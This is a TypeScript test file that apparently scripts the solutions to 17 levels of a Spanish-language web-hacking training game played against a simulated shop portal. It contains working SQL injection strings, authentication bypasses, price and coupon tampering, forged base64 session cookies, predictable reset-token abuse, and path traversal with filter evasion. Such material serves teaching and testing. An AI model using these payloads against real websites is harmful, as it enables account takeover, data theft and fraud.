import assert from "node:assert/strict";
import {siteFor,type Site,type WebResponse} from "../../services/portal/portal.ts";
const KEY="UG-a1b2-c3d4-e5f6";
const CODE=/UG-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}/g;
/** Navegador mínimo: guarda cookies, sigue redirecciones y envía formularios como lo hace el del juego. */
export function portalBrowser(level: number, seed = "semilla", site: Site = siteFor(level, KEY, seed, (id) => "CT-" + id.slice(0, 4).padEnd(4, "0") + "-0000")) {
  const cookies: Record<string, string> = {};
  const parse = (text: string) => Object.fromEntries(new URLSearchParams(text));
  const absorb = (res: WebResponse) => {
    for (const [name, value] of Object.entries(res.setCookies)) value === null ? delete cookies[name] : (cookies[name] = value);
    return res;
  };
  const send = (method: string, url: string, body = ""): WebResponse => {
    const cut = url.indexOf("?"),
      res = absorb(site.handle({ method, path: decodeURIComponent(cut < 0 ? url : url.slice(0, cut)), query: cut < 0 ? {} : parse(url.slice(cut + 1)), body: parse(body), cookies: { ...cookies } }));
    return res.status === 303 ? send("GET", res.headers.Location) : res;
  };
  return {
    cookies,
    site,
    get: (url: string) => send("GET", url),
    post: (url: string, fields: Record<string, string | number> = {}) => send("POST", url, new URLSearchParams(Object.fromEntries(Object.entries(fields).map(([k, v]) => [k, String(v)]))).toString()),
    search: (q: string) => send("GET", "/buscar?q=" + encodeURIComponent(q)),
    burst(url: string, times: number) {
      return site.batch(Array.from({ length: times }, () => ({ method: "POST", path: url, query: {}, body: {}, cookies: { ...cookies } }))).map(absorb);
    },
  };
}
type B = ReturnType<typeof portalBrowser>;
export const order = (b: B) => {
  b.post("/pedido/crear");
  b.post("/pedido/pagar", { tarjeta: "0000" });
  return b.post("/pedido/confirmar").body;
};
export const envPath = (b: B) => b.get("/albaran?doc=LEEME.txt").body.match(/\/srv\/portal\/(config\/[\w.]+)/)![1];

export const solvePortal: Record<number, (b: B) => string> = {
  1: (b) => {
    assert.match(b.search("pera").body, /Pera del huerto/);
    const page = b.search("d'estiu");
    assert.equal(page.status, 500);
    assert.match(page.body, /LIKE &#?\w*;?%d'estiu%|LIKE '%d'estiu%'/);
    return page.body;
  },
  2: (b) => {
    assert.doesNotMatch(b.search("a").body, CODE);
    return b.search("' OR 1=1 -- ").body;
  },
  3: (b) => {
    b.post("/entrar", { usuario: "' OR 1=1 -- ", clave: "x" });
    assert.match(b.get("/panel").body, /como <strong>tere<\/strong>/, "el truco general entra con la primera cuenta, no con la de Mara");
    assert.doesNotMatch(b.get("/panel").body, CODE);
    b.post("/salir");
    b.post("/entrar", { usuario: "mara' -- ", clave: "da igual" });
    return b.get("/panel").body;
  },
  4: (b) => {
    assert.match(b.search("' UNION SELECT 1 -- ").body, /same number of result columns/);
    const table = b.search("' UNION SELECT name, sql, 1 FROM sqlite_master -- ").body.match(/<td>(notas_internas|apuntes_gerencia|avisos_privados)<\/td>/)![1];
    return b.search(`' UNION SELECT texto, 1, 1 FROM ${table} -- `).body;
  },
  5: (b) => {
    assert.match(b.search("d'estiu").body, /prueba antes aquí los trucos/);
    assert.doesNotMatch(b.search("d'estiu").body, CODE);
    const attack = b.search("' OR 1=1 -- ");
    assert.equal(attack.status, 200);
    assert.match(attack.body, /0 resultados/);
    assert.match(b.search("' UNION SELECT name, sql, 1 FROM sqlite_master -- ").body, /0 resultados/);
    return b.search("d'estiu").body;
  },
  6: (b) => {
    b.post("/cesta/anadir", { producto: 4, cantidad: 10 });
    assert.match(b.post("/cesta/cupon", { codigo: "primerbrindis" }).body, /Total: 26,10 €/);
    assert.match(b.post("/cesta/cupon", { codigo: "PRIMERBRINDIS" }).body, /2 cupones aplicados/);
    return order(b);
  },
  7: (b) => {
    b.post("/cesta/anadir", { producto: 5, cantidad: -5 });
    assert.match(b.get("/cesta").body, /Total: -12,50 €/);
    return order(b);
  },
  8: (b) => {
    assert.match(b.get("/catalogo").body, /type="hidden" name="precio" value="290"/);
    b.post("/cesta/anadir", { producto: 4, cantidad: 1, precio: 1 });
    assert.match(b.get("/cesta").body, /Total: 0,01 €/);
    return order(b);
  },
  9: (b) => {
    b.post("/cesta/anadir", { producto: 1, cantidad: 12 });
    b.post("/pedido/crear");
    assert.equal(b.post("/pedido/pagar", { tarjeta: "0000" }).status, 402);
    return b.post("/pedido/confirmar").body;
  },
  10: (b) => {
    const pristine=b.site.snapshot();
    assert.match(b.post("/lote/reservar").body, /Reservas aceptadas: <strong>1<\/strong>/);
    assert.equal(b.post("/lote/reservar").status, 409);
    assert.doesNotMatch(b.get("/lote").body, CODE);
    b.site.restore(pristine);
    assert.deepEqual(b.burst("/lote/reservar", 2).map((res) => res.status), [303, 303]);
    return b.get("/lote").body;
  },
  11: (b) => {
    b.post("/recuperar", { usuario: "tere" });
    const mine = Number(b.get("/correo").body.match(/token=(\d+)/)![1]);
    b.post("/recuperar", { usuario: "mara" });
    assert.doesNotMatch(b.get("/correo").body, new RegExp("token=" + (mine + 1)), "el correo de Mara no llega al buzón de Tere");
    assert.match(b.get("/recuperar/nueva?token=" + (mine + 1)).body, /cuenta <strong>mara<\/strong>/);
    b.post("/recuperar/nueva", { token: mine + 1, clave: "nueva-clave" });
    assert.equal(b.get("/recuperar/nueva?token=" + (mine + 1)).status, 400, "usado una vez, deja de valer");
    b.post("/entrar", { usuario: "mara", clave: "nueva-clave" });
    return b.get("/panel").body;
  },
  12: (b) => {
    const old = b.get("/correo").body.match(/Hace 21 días[\s\S]*?token=([0-9a-f]+)/)![1];
    b.post("/recuperar/nueva", { token: old, clave: "otra-clave" });
    b.post("/entrar", { usuario: "tere", clave: "otra-clave" });
    return b.get("/panel").body;
  },
  13: (b) => {
    b.post("/entrar", { usuario: "tere", clave: "rincon-2026" });
    assert.equal(Buffer.from(b.cookies.cuenta, "base64").toString(), "tere");
    assert.doesNotMatch(b.get("/panel").body, CODE);
    b.cookies.cuenta = Buffer.from("mara").toString("base64");
    return b.get("/panel").body;
  },
  14: (b) => {
    assert.match(b.get("/albaran?doc=albaran-0412.txt").body, /ALBARÁN 0412/);
    assert.match(b.get("/albaran?doc=no-existe.txt").body, /No existe el archivo <code>\/srv\/portal\/albaranes\/no-existe\.txt/);
    return b.get("/albaran?doc=../" + envPath(b)).body;
  },
  15: (b) => {
    const blocked = b.get("/albaran?doc=../" + envPath(b));
    assert.equal(blocked.status, 404);
    assert.match(blocked.body, /\/srv\/portal\/albaranes\/config\//, "el error enseña lo que quedó tras el filtro");
    return b.get("/albaran?doc=....//" + envPath(b)).body;
  },
  16: (b) => {
    assert.equal(b.post("/logo", { nombre: "pagina.html", contenido: "x" }).status, 400);
    const image = b.post("/logo", { nombre: "logo-rincon.png", contenido: "x" });
    assert.equal(image.headers["X-Tipo-Entregado"], "image/png");
    assert.doesNotMatch(image.body, CODE);
    const page = b.post("/logo", { nombre: "logo.png.html", contenido: "hola" });
    assert.equal(page.headers["X-Tipo-Entregado"], "text/html");
    return page.body;
  },
  17: (b) => {
    assert.match(b.search("' OR 1=1 -- ").body, /0 resultados/);
    b.post("/entrar", { usuario: "mara' -- ", clave: "x" });
    assert.equal(b.get("/panel").status, 401);
    b.post("/entrar", { usuario: "tere", clave: "rincon-2026" });
    assert.equal(b.get("/panel/campana").status, 403);
    b.post("/cesta/anadir", { producto: 4, cantidad: 10 });
    b.post("/cesta/cupon", { codigo: "PRIMERBRINDIS" });
    assert.match(b.post("/cesta/cupon", { codigo: "PRIMERBRINDIS" }).body, /un solo uso/);
    assert.equal(b.post("/cesta/anadir", { producto: 4, cantidad: -1 }).status, 400);
    assert.equal(b.post("/pedido/confirmar").status, 409);
    assert.equal(b.get("/albaran?doc=../" + envPath(b)).status, 404);
    const env = b.get("/albaran?doc=....//" + envPath(b)).body;
    assert.match(env, /SESION_FORMATO=base64\(usuario\)/);
    b.cookies.cuenta = Buffer.from(env.match(/USUARIO_GERENCIA=([\w.]+)/)![1]).toString("base64");
    assert.match(b.get("/panel").body, /\/panel\/campana/);
    return b.get("/panel/campana").body;
  },
};

